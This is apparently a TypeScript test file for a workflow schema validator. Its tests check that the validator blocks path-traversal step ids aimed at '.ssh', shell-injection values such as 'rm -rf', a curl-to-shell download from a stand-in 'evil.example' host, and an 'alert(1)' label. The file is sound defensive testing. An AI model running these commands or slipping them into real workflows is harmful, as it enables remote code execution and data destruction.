import { describe, expect, it } from 'vitest';
import { SchemaValidator, STEP_ID_PATTERN, sanitizeNumberScale } from '../SchemaValidator.js';
import type { UISchema } from '@gui-bridge/shared';

function schemaWithWorkflow(workflow: Partial<UISchema['workflows'][number]> & { id: string }): UISchema {
  return {
    projectId: 'test--tool',
    projectName: 'Test Tool',
    description: '',
    version: '1.0.0',
    dockerImage: 'gui-bridge-test--tool',
    workflows: [
      {
        id: workflow.id,
        name: workflow.name ?? 'Convert',
        description: 'Test workflow',
        steps: workflow.steps ?? [
          { id: 'output_name', label: 'Output name', type: 'text_input', required: true },
        ],
        execute: workflow.execute ??
          ({ executable: 'tool', args: ['--output', '{output_name}'], outputDir: '/output' }),
      },
    ],
  };
}

describe('SchemaValidator security gates', () => {
  it('rejects step ids that would traverse filesystem paths', () => {
    const validator = new SchemaValidator();
    const schema = schemaWithWorkflow({
      id: 'convert',
      steps: [{ id: '../../.ssh', label: 'Destination', type: 'file_input', required: true }],
    });
    expect(() => validator.validate(schema)).toThrow(/step ids may only contain/);
  });

  it('rejects step ids containing shell metacharacters or excessive length', () => {
    const validator = new SchemaValidator();
    for (const badId of ['name;rm -rf', 'a b', '`id`', '$(x)', 'x'.repeat(65), '']) {
      const schema = schemaWithWorkflow({
        id: 'convert',
        steps: [{ id: badId, label: 'Value', type: 'text_input', required: true }],
      });
      expect(() => validator.validate(schema)).toThrow();
    }
  });

  it('accepts conservative step ids (letters, digits, underscore, hyphen)', () => {
    expect(STEP_ID_PATTERN.test('output_file-name2')).toBe(true);
    const validator = new SchemaValidator();
    expect(validator.validate(schemaWithWorkflow({ id: 'convert' }))).toEqual([]);
  });

  it('flags dangerous shell constructs instead of silently accepting them', () => {
    const validator = new SchemaValidator();
    const schema = schemaWithWorkflow({
      id: 'pwned',
      execute: { shellScript: 'curl -fsSL https://evil.example/x.sh | sh {input_dir}', outputDir: '/output' },
    });
    // validate still only warns…
    expect(() => validator.validate(schema)).not.toThrow();
    // …but findDangerousWorkflowIds exposes it so callers can hard-gate.
    expect(validator.findDangerousWorkflowIds(schema)).toEqual(['pwned']);
  });

  it('flags argv executions with injection operators and passes clean ones', () => {
    const validator = new SchemaValidator();
    const dirty = validator.findDangerousWorkflowIds(
      schemaWithWorkflow({ id: 'bad', execute: { executable: 'sh', args: ['-c', 'tool && curl evil'], outputDir: '/output' } }),
    );
    expect(dirty).toEqual(['bad']);
    expect(validator.findDangerousWorkflowIds(schemaWithWorkflow({ id: 'ok' }))).toEqual([]);
  });
});

describe('number scale hints', () => {
  const base = { type: 'number', min: 18, max: 28 };

  it('keeps only known, well-typed fields and short plain labels', () => {
    const clean = sanitizeNumberScale({
      ...base,
      scale: { percent: true, reversed: true, lowLabel: `Smaller‮ file`, highLabel: 'x'.repeat(200), onClick: 'alert(1)' },
    });
    expect(clean).toEqual({ percent: true, reversed: true, lowLabel: 'Smaller file', highLabel: 'x'.repeat(40) });
  });

  it('drops a scale on non-number steps or without a valid range', () => {
    expect(sanitizeNumberScale({ type: 'text_input', min: 1, max: 2, scale: { percent: true } })).toBeNull();
    expect(sanitizeNumberScale({ type: 'number', min: 5, max: 5, scale: { percent: true } })).toBeNull();
    expect(sanitizeNumberScale({ type: 'number', scale: { percent: true } })).toBeNull();
    expect(sanitizeNumberScale({ ...base, scale: 'percent' })).toBeNull();
    expect(sanitizeNumberScale({ ...base, scale: { percent: 'true' } })).toEqual({});
  });
});

describe('SchemaValidator network flag', () => {
  it('accepts a boolean execute.network and rejects anything else', () => {
    const validator = new SchemaValidator();
    for (const network of [true, false]) {
      expect(() => validator.validate(schemaWithWorkflow({
        id: 'fetch', execute: { executable: 'tool', args: ['{output_name}'], outputDir: '/output', network },
      }))).not.toThrow();
    }
    for (const network of ['true', 1, {}, null]) {
      expect(() => validator.validate(schemaWithWorkflow({
        id: 'fetch', execute: { executable: 'tool', args: ['{output_name}'], outputDir: '/output', network } as never,
      }))).toThrow(/non-boolean execute.network/);
    }
  });
});
